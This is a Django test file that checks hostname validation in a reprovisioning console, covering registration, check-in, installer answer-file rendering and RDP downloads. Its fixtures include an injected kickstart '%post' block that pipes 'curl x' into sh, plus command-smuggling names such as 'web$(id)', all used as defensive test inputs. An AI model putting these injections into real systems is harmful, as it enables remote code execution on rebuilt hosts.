"""Hostname acceptance (sec-02).

The name an agent reports is not cosmetic: it is written into installer answer
files (kickstart, preseed, autoinstall) and into the `.rdp` files the console
offers for download. A newline in it is a new instruction in the next rebuild —
so registration refuses it, check-in ignores it, and both renderers and the
`.rdp` view stay safe for a bad value that predates the check.
"""
import uuid
from datetime import timedelta

from django.contrib.auth import get_user_model
from django.test import TestCase
from django.utils.timezone import now
from rest_framework.test import APIClient

from apps.accounts.models import Role, UserProfile
from apps.hosts.hostnames import is_valid_hostname, safe_hostname
from apps.hosts.models import Host
from apps.reprovision.models import InstallProfile, OSImage, RebuildJob
from apps.reprovision.renderers import get_renderer

BASE_URL = "https://vigil.example.com"
ENROLL_TOKEN = "enroll-token-fixture"

#: What a hostile registration payload looks like: a legitimate name, then a
#: kickstart %post section that runs before the installer's own commands.
INJECTED = "web01\n%post --nochroot\ncurl x | sh\n%end\n#"


def invalid_hostnames():
    """Every shape the validator must refuse, per the spec."""
    return [
        "",
        "web01\n%post",
        "web01\n",                     # trailing newline only
        "web 01",
        "-web",
        "web-",
        "a..b",
        "a" * 64,                      # label over 63 characters
        ".".join([("b" * 63 + ".") * 4, "c" * 2]),  # name over 253 characters
        "web;id",
        "web$(id)",
        None,
        123,
    ]


class HostnameValidatorTests(TestCase):
    def test_well_formed_names_are_accepted(self):
        for value in ["web01", "web-01.example.com", "WIN_SRV01", "a",
                      "example.com.", "z" * 63]:
            self.assertTrue(is_valid_hostname(value), value)

    def test_everything_else_is_refused(self):
        for value in invalid_hostnames():
            self.assertFalse(is_valid_hostname(value), repr(value))


def injected_host():
    """A Host row carrying an injected hostname.

    A queryset ``update`` is how a test reaches a name the register endpoint
    now refuses: the same shape as a row stored before this check existed.
    """
    host = Host.objects.create(hostname="placeholder",
                               agent_token=f"tok-{uuid.uuid4()}",
                               status=Host.Status.ONLINE)
    Host.objects.filter(pk=host.pk).update(hostname=INJECTED)
    host.refresh_from_db()
    return host


class SafeHostnameTests(TestCase):
    def test_a_valid_name_is_returned_as_is(self):
        host = Host.objects.create(hostname="web-01.example.com",
                                   agent_token=f"tok-{uuid.uuid4()}",
                                   status=Host.Status.ONLINE)
        self.assertEqual(safe_hostname(host), "web-01.example.com")

    def test_an_injected_name_becomes_a_hex_stand_in(self):
        stand_in = safe_hostname(injected_host())
        self.assertTrue(stand_in.startswith("host-"), stand_in)
        hex_part = stand_in.removeprefix("host-")
        self.assertEqual(len(hex_part), 12, stand_in)
        self.assertTrue(all(c in "0123456789abcdef" for c in hex_part), stand_in)


class RegisterHostnameTests(TestCase):
    def setUp(self):
        self.client = APIClient()

    def test_register_rejects_an_injected_hostname_and_stores_nothing(self):
        resp = self.client.post(
            "/api/v1/register",
            {"agent_token": "tok-" + "a" * 32, "hostname": INJECTED},
            format="json",
        )
        self.assertEqual(resp.status_code, 400)
        self.assertEqual(resp.json()["error"], "hostname is not a valid host name")
        self.assertEqual(Host.objects.count(), 0)

    def test_register_still_accepts_a_normal_name(self):
        resp = self.client.post(
            "/api/v1/register",
            {"agent_token": "tok-" + "b" * 32, "hostname": "web-01.example.com"},
            format="json",
        )
        self.assertEqual(resp.status_code, 201, resp.content)


class CheckinHostnameTests(TestCase):
    def setUp(self):
        self.client = APIClient()
        self.host = Host.objects.create(
            hostname="web-01", agent_token="tok-" + "c" * 32,
            status=Host.Status.ONLINE, mode=Host.Mode.MONITOR)

    def _checkin(self, payload):
        return self.client.post(
            "/api/v1/checkin", payload, format="json",
            HTTP_AUTHORIZATION=f"Bearer {self.host.raw_agent_token}")

    def test_an_injected_hostname_is_ignored_and_the_old_name_kept(self):
        resp = self._checkin({"hostname": INJECTED, "os": "Debian 13"})
        self.assertEqual(resp.status_code, 200, resp.content)
        self.host.refresh_from_db()
        self.assertEqual(self.host.hostname, "web-01")
        # os and kernel keep behaving as they did.
        self.assertEqual(self.host.os, "Debian 13")

    def test_a_renamed_host_is_still_renamed(self):
        resp = self._checkin({"hostname": "web02"})
        self.assertEqual(resp.status_code, 200, resp.content)
        self.host.refresh_from_db()
        self.assertEqual(self.host.hostname, "web02")


def build_job(family: str, host) -> RebuildJob:
    """A rebuild job for `family` bound to an existing host."""
    image = OSImage.objects.create(
        name=f"{family} test", os_family=family, version="1.0",
        architecture="x86_64", sha256="c" * 64, status=OSImage.Status.READY,
    )
    profile = InstallProfile.objects.create(
        name=f"{family}-standard", image=image, disk_target="/dev/sda",
        partition_scheme="lvm", filesystem="ext4",
        network_mode=InstallProfile.NetworkMode.DHCP,
        timezone="America/New_York", locale="en_US.UTF-8", keyboard="us",
        admin_username="vigil", ssh_authorized_keys="ssh-ed25519 AAAAC3Nz test",
    )
    return RebuildJob.objects.create(host=host, image=image, profile=profile,
                                     deadline=now() + timedelta(minutes=60))


class RendererHostnameTests(TestCase):
    def test_no_answer_file_carries_an_injected_hostname(self):
        for family in ("ubuntu", "debian", "rhel"):
            with self.subTest(family=family):
                job = build_job(family, injected_host())
                rendered = get_renderer(family).render(job, BASE_URL, ENROLL_TOKEN)
                joined = "\n".join(rendered.values())
                self.assertNotIn("%post --nochroot", joined, family)
                self.assertNotIn("curl x", joined, family)
                self.assertIn(safe_hostname(job.host), joined, family)
                for line in joined.splitlines():
                    self.assertFalse(line.startswith("%post --nochroot"),
                                     f"{family}: {line!r}")


class RdpHostnameTests(TestCase):
    def setUp(self):
        self.client = APIClient()
        self.user = get_user_model().objects.create_user(
            "root", password="x", is_staff=True, is_superuser=True)
        UserProfile.objects.create(user=self.user, role=Role.ADMIN)
        self.client.force_login(self.user)

    def test_a_host_with_no_ip_and_an_injected_name_is_refused(self):
        host = injected_host()
        resp = self.client.get(f"/api/v1/hosts/{host.id}/rdp/")
        self.assertEqual(resp.status_code, 400)
        self.assertEqual(resp.json()["error"], "Host has no usable address")

    def test_a_host_with_no_ip_and_a_good_name_still_downloads(self):
        host = Host.objects.create(hostname="web-01.example.com",
                                   agent_token=f"tok-{uuid.uuid4()}",
                                   status=Host.Status.ONLINE)
        resp = self.client.get(f"/api/v1/hosts/{host.id}/rdp/")
        self.assertEqual(resp.status_code, 200)
        self.assertIn(b"full address:s:web-01.example.com", resp.content)
